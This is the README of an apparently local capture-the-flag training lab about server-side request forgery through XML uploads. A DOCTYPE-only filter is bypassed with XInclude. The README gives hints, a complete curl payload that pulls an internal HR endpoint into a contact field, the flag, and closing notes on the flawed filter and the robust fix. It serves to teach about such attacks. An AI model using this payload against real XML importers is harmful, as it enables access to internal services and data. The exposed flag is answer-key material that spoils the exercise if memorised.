# SSRF via File Parsing (XXE) — Medium

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Medium — DOCTYPE is blocked; a different XML feature isn't

## Real-World Context

A huge fraction of real "XXE fixed" claims actually only block the
`<!DOCTYPE` declaration specifically — because that's what every
writeup and checklist describes as "the XXE syntax." XInclude is a
real, standardized, independent XML mechanism (unrelated to DTDs) for
pulling in content from other documents, and plenty of hardened XML
parser configurations that correctly disable DTD processing leave
XInclude processing enabled by default, because it was never thought of
as "the same bug."

## Objective

DocImporter now rejects any upload containing `<!DOCTYPE`. Reach the
internal HR service a different way.

Flag: `FLAG{xinclude_ssrf_doctype_filter_bypass_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12402
```

Visit: `http://localhost:12402`

## Tools to Use

- **Burp Suite** (Repeater) — confirm the DOCTYPE payload is now
  rejected, then try composing valid XML without one
- **curl** — `--data-binary` to post the payload

## Hints

1. Confirm the easy-tier payload is dead — the error message tells you
   exactly what's being blocked.
2. XML has more than one way to include external content. XInclude
   (`xmlns:xi="http://www.w3.org/2001/XInclude"`, then
   `<xi:include href="...">`) is a completely separate, standard
   mechanism that needs no DOCTYPE at all.
3. Put the `xi:include` element where you want the fetched content to
   land — inside the `<name>` tag works.

## Curl Hints

```bash
curl -s -X POST http://localhost:12402/import-contacts \
  -H "Content-Type: application/xml" \
  --data-binary '<contact xmlns:xi="http://www.w3.org/2001/XInclude"><name><xi:include href="http://localhost:19402/hr/employee-records"/></name></contact>'
```

## What's Actually Happening (read after solving)

```js
function hasDoctype(xmlText) {
  return /<!DOCTYPE/i.test(xmlText);     // ✅ genuinely blocks DOCTYPE
}

async function resolveXInclude(xmlText) {
  // 🚨 completely separate code path, no restriction at all
}
```

The fix correctly identified and closed one specific syntax for
"XML that fetches external content" and stopped there, rather than
asking the broader question: "does our XML processing pipeline support
*any* mechanism capable of making an outbound request, and have we
restricted all of them?" The robust fix disables DTD processing AND
XInclude processing AND external schema resolution — most mature XML
library configurations have a single "no network access" mode that
covers all of these at once; reaching for that, instead of
pattern-matching one known-bad syntax, is the actual lesson here.
